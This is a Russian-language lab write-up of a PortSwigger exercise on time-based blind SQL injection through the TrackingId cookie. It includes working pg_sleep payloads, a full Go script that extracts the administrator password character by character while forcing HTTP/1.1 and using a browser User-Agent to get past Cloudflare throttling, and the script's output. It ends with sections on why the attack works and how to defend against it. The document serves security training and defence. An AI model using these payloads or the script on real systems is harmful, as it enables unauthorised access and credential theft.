# Lab: Blind SQL injection with time delays and information retrieval


| | |
|---|---|
| **Платформа / Событие** | portswigger/sqli |
| **Категория** | web |
| **Сложность** | PRACTITIONER |
| **Статус** | done |
| **Дата решения** | 11.12.2026 |
| **Ссылка на таск** | https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval |

## TL;DR

Blind SQL injection в cookie `TrackingId` с извлечением данных через time-based задержки (`pg_sleep`). Приложение не возвращает результаты запроса и не меняет поведение при ошибках, но исполняет SQL синхронно — поэтому условие `CASE WHEN` с `pg_sleep(10)` vs `pg_sleep(0)` даёт различимый по времени канал утечки. Путь: проверка инъекции через задержку → подтверждение пользователя → определение длины пароля → посимвольное извлечение через `SUBSTRING` (автоматизировано Go-скриптом, так как Burp Intruder в Community Edition не даёт стабильных результатов из-за HTTP/2-проблем с Cloudflare и троттлинга). Фикс: параметризация cookie + кастомные сообщения об ошибках + rate-limit.

## Recon

Лаба — магазин "We Like To Shop". На главной странице видны категории товаров и карточки. В `DevTools` -> `Application` -> `Cookies` видны две куки: `TrackingId` (аналитический токен, выглядит как случайная строка) и `session`. Запрос к `/filter?category=Gifts` возвращает обычный HTML без SQL-ошибок — значит, error-based вектор закрыт, нужно искать blind-канал. Название лабы прямо подсказывает: time-based delays.


## Steps

> Для URL-кодирования нажмите `CTRL+U` в Burp Suite

### 1. Ищем уязвимость

используем payload из прошлой лабы: `' AND 1=CAST((SELECT 'test') AS INT)-- -`

Но сайт отрабатывает без ошибок, значит тут дело не в ошибке.
Из названия лабы следует, что это `blind-with-time-delayes` крч `time-based`

Пробуем `'%3BSELECT+CASE+WHEN+(1=1)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END--`:

И в итоге страница вернет результат через 10 секунд.
Однако стоит понимать, что здесь критически важен `%3B` тк это
url-encoded `;`, ибо если просто поставить его, то в запрос
наш пейлоад не попадет, а будет воспринят как другая куки.

> Почему приложение раскодирует наш запрос?
> Потому что это стандарт. (Уровень Веб-приложения) По стандарту HTTP, браузеры и клиенты
> **всегда** URL-кодируют спецсимволы внутри значений кук.
> (потому что `;`, `'` и тп внутри значения куки запрещены и будут рассмотрены как разделитель и тп)

Пробуем `'%3BSELECT+CASE+WHEN+(1=2)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END--`:

В итоге страница мгновенно вернет результат

### 2. Подтверждаем наличие пользователя `administrator`

Пейлоад: `'%3BSELECT+CASE+WHEN+(username='administrator')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--`

Через 10 секунд страничка прогружается, значит такой пользователь есть

### 3. Узнаем длину пароля

Пейлоад: `'%3BSELECT+CASE+WHEN+(username='administrator'+AND+LENGTH(password)>1)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--`

Дальше нужно менять длину пока условие не нарушится.

> Может показаться что такая логика работает:
> Для быстроты можно поменять действия `THEN` и `ELSE` местами:
> `'%3BSELECT+CASE+WHEN+(username='administrator'+AND+LENGTH(password)>1)+THEN+pg_sleep(0)+ELSE+pg_sleep(10)+END+FROM+users--`
> но нет, потому что теперь для каждой строки где пользователь не админ или длина пароля не та мы будем получать 10 секунд ожидания и они будут суммироваться, так что это плохая стратегия

Последний запрос, который отработал долго:
`'%3BSELECT+CASE+WHEN+(username='administrator'+AND+LENGTH(password)>19)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--`

значит длина пароля 20 символов.

### 4. Определяем пароль

Теперь самое страшное, нам нужно сделать тоже самое, но с каждым символом
чтобы определить пароль.

Переходим в `Intruder`:

Payload: `'%3BSELECT+CASE+WHEN+(username='administrator'+AND+SUBSTRING(password,1,1)='a')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--`

Тут можно сделать атаку двойным пейлоадом (в `Cluster Bomb Attack`), но это долго...
Поэтому я по привычке с такими лабами составил скрипт и вот как он отработал:

```bash
go run solve.go
Взламываем пароль пользователя administrator (длина 20)...

Позиция  1/20: ............. ✓ 'm' (10.3 сек)
Позиция  2/20: ...... ✓ 'f' (10.3 сек)
Позиция  3/20: ............ ✓ 'l' (10.4 сек)
Позиция  4/20: ..... ✓ 'e' (10.3 сек)
Позиция  5/20: ........................................................... ✓ '6' (10.3 сек)
Позиция  6/20: . ✓ 'a' (10.3 сек)
Позиция  7/20: ........................................................ ✓ '3' (10.3 сек)
Позиция  8/20: ....................................................... ✓ '2' (10.3 сек)
Позиция  9/20: .......................... ✓ 'z' (10.3 сек)
Позиция 10/20: ........... ✓ 'k' (10.4 сек)
Позиция 11/20: ... ✓ 'c' (10.4 сек)
Позиция 12/20: ..................................................... ✓ '0' (10.3 сек)
Позиция 13/20: ........................ ✓ 'x' (10.4 сек)
Позиция 14/20: .............. ✓ 'n' (10.4 сек)
Позиция 15/20: ....................... ✓ 'w' (10.4 сек)
Позиция 16/20: ................... ✓ 's' (10.4 сек)
Позиция 17/20: ... ✓ 'c' (10.4 сек)
Позиция 18/20: ................. ✓ 'q' (10.3 сек)
Позиция 19/20: ......................................................... ✓ '4' (10.4 сек)
Позиция 20/20: ....................... ✓ 'w' (10.4 сек)

========================================
Пароль: mfle6a32zkc0xnwscq4w
========================================
Логин: administrator
URL: https://0ab800aa03740543811c939c00fc00f7.web-security-academy.net/login
```

Скрипт на golang:
```go
package main

import (
	"crypto/tls"
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"
)

const (
	labID         = "0ab800aa03740543811c939c00fc00f7" // замени на свой
	sessionCookie = "zH7RHGko31KqdRsgdzVSd6coxmKi2BV1" // замени на свой
	username      = "administrator"
	passwordLen   = 20
	sleepSec      = 10
	thresholdSec  = 8
)

var alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"

func main() {
	baseURL := fmt.Sprintf("https://%s.web-security-academy.net/", labID)

	// Ключевое: отключаем HTTP/2, форсим HTTP/1.1
	transport := &http.Transport{
		TLSClientConfig: &tls.Config{
			NextProtos: []string{"http/1.1"}, // только HTTP/1.1
		},
		MaxIdleConns:        10,
		IdleConnTimeout:     30 * time.Second,
		DisableCompression:  false,
	}

	client := &http.Client{
		Transport: transport,
		Timeout:   20 * time.Second,
	}

	var password strings.Builder
	fmt.Printf("Взламываем пароль пользователя %s (длина %d)...\n\n", username, passwordLen)

	for pos := 1; pos <= passwordLen; pos++ {
		fmt.Printf("Позиция %2d/%d: ", pos, passwordLen)

		found := false
		for _, ch := range alphabet {
			char := string(ch)
			payload := fmt.Sprintf(
				"'%%3BSELECT+CASE+WHEN+(username='%s'+AND+SUBSTRING(password,%d,1)='%s')+THEN+pg_sleep(%d)+ELSE+pg_sleep(0)+END+FROM+users--",
				username, pos, char, sleepSec,
			)

			req, err := http.NewRequest("GET", baseURL, nil)
			if err != nil {
				fmt.Printf("ошибка запроса: %v\n", err)
				return
			}

			// Человеческий User-Agent как у Burp/Chrome
			req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
			req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
			req.Header.Set("Accept-Language", "en-US,en;q=0.5")
			req.Header.Set("Cookie", fmt.Sprintf("TrackingId=%s; session=%s", payload, sessionCookie))

			start := time.Now()
			resp, err := client.Do(req)
			elapsed := time.Since(start)

			if err != nil {
				fmt.Printf("\n[!] ошибка на символе '%s': %v\n", char, err)
				// Пауза перед retry
				time.Sleep(2 * time.Second)
				continue
			}
			io.ReadAll(resp.Body)
			resp.Body.Close()

			fmt.Printf(".")

			if elapsed.Seconds() >= float64(thresholdSec) {
				fmt.Printf(" ✓ '%s' (%.1f сек)\n", char, elapsed.Seconds())
				password.WriteString(char)
				found = true
				break
			}
		}

		if !found {
			fmt.Printf(" ✗ символ не найден\n")
			password.WriteString("?")
		}

		// Небольшая пауза между позициями, чтобы Cloudflare не банал
		time.Sleep(500 * time.Millisecond)
	}

	fmt.Printf("\n========================================\n")
	fmt.Printf("Пароль: %s\n", password.String())
	fmt.Printf("========================================\n")
	fmt.Printf("Логин: %s\n", username)
	fmt.Printf("URL: %slogin\n", baseURL)
}
```


И того пароль: `mfle6a32zkc0xnwscq4w`

Тем временем `Burp Intruder` даже спустя долгое время обнаружил лишь это:
![fig1.png](fig1.png)

> Вот почему бывает важно кодить

## Why it works

Ментальная модель: **приложение доверяет cookie `TrackingId` как «своим» внутренним данным** и конкатенирует её значение в SQL-запрос без параметризации. При этом оно не возвращает результат запроса и не различает «нашлось» / «не нашлось» / «ошибка» — то есть классические in-band каналы (UNION, error-based) недоступны. Но запрос выполняется **синхронно**: приложение ждёт ответа от БД перед тем, как отдать HTTP-ответ. Это открывает **side-channel через время ответа**.

Три механизма работают вместе:

1. **Разделитель операторов через URL-encoding.** `;` в значении cookie HTTP-парсер трактует как разделитель между разными куками, поэтому payload обрывается. `%3B` (URL-encoded `;`) проходит парсер как обычные символы, а веб-фреймворк декодирует его обратно в `;` уже внутри строки — и SQL получает настоящий разделитель операторов. Без `%3B` инъекция мертва: точка с запятой остаётся внутри строкового литерала.

2. **`CASE WHEN` как булев оракул.** `pg_sleep` вызывается условно: если предикат истинен — 10 секунд, если ложен — 0. Приложение не знает об этом условии, оно просто ждёт. Разница во времени ответа (10 сек vs мгновенно) — это бит информации.

3. **Посимвольное извлечение через `SUBSTRING`.** Один запрос = один бит (совпал символ или нет). Для 20-символьного пароля из 62-символьного алфавита нужно 20 × 62 = 1240 запросов в худшем случае. Это терпимо вручную через Intruder (с Resource Pool = 1 поток), но Go-скрипт быстрее и стабильнее: Community Edition Burp форсит HTTP/2, Cloudflare закрывает соединение (`GoAwayFrame before SETTINGS`), а ручной HTTP/1.1-клиент с человеческим User-Agent проходит чисто.

**Почему нельзя менять `THEN` и `ELSE` местами для «ускорения».** Запрос `SELECT CASE ... FROM users` выполняется для **каждой строки** таблицы `users`. Если в таблице 2 пользователя (administrator + кто-то ещё), то при инвертированных ветках «неугаданный» пользователь всё равно попадает в `pg_sleep(10)` — и задержка суммируется. Условие становится неразличимым. Правило: в time-based инъекциях через таблицу всегда ограничивай выборку одной строкой (`WHERE username='...'`) или используй скалярный подзапрос.

Класс: [CWE-89](https://cwe.mitre.org/data/definitions/89.html) (SQL Injection) + [CWE-208](https://cwe.mitre.org/data/definitions/208.html) (Observable Timing Discrepancy).

## Defense

Основной механизм — **параметризация cookie** на том же уровне, что и URL-параметров. Значение `TrackingId` должно передаваться как bind-параметр (`%s` в psycopg2, `?` в JDBC через `PreparedStatement.setString`), а не склеиваться в SQL-строку. `TrackingId` — такое же пользовательское входное значение, как `category` в URL; то, что оно пришло в cookie, не делает его «доверенным».

Defense-in-depth:

- **Валидация формата cookie.** `TrackingId` — токен фиксированной длины из `[a-zA-Z0-9]`. Белый список символов + проверка длины отрезают инъекцию на входе, даже если параметризация по какой-то причине сломалась.
- **Асинхронное выполнение аналитики.** Запрос трекинга не должен блокировать HTTP-ответ. Если приложение пишет в БД асинхронно (очередь, fire-and-forget), time-based канал исчезает — клиент не видит задержку БД.
- **Rate-limit и мониторинг.** Time-based инъекция требует сотни запросов с измерением времени ответа. Аномальное число запросов с высокой дисперсией времени ответа от одного IP — сигнал для WAF.
- **Минимальные привилегии БД-пользователя.** Сервису трекинга нужен `SELECT` только по таблице `tracking`; без прав на `users` инъекция не сможет прочитать чужую таблицу.

Ключевая формулировка: дыра не в том, что cookie можно подменить — cookie всегда можно подменить. Дыра в том, что подменённое значение стало кодом, а не данными, и время выполнения этого кода стало наблюдаемым каналом утечки.

## Artifacts

- `solve.go` — Go-скрипт для посимвольного извлечения пароля через time-based blind SQLi. Форсит HTTP/1.1 (обход Cloudflare GoAway), использует человеческий User-Agent, измеряет время ответа, собирает пароль в консоль.
- `fig1.png` — скриншот Burp Intruder (Cluster Bomb, 1240 запросов), показывающий, что все ответы имеют одинаковое время (~77 мс) из-за потерянного `x'` в начале payload — инъекция не сработала, `;` осталась внутри строкового литерала.


## References

- [PortSwigger, Lab: Blind SQL injection with time delays and information retrieval](https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval)
- [PortSwigger, Blind SQL injection (теория)](https://portswigger.net/web-security/sql-injection/blind)
- [PortSwigger, SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- [OWASP, SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [OWASP, SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- [CWE-208: Observable Timing Discrepancy](https://cwe.mitre.org/data/definitions/208.html)
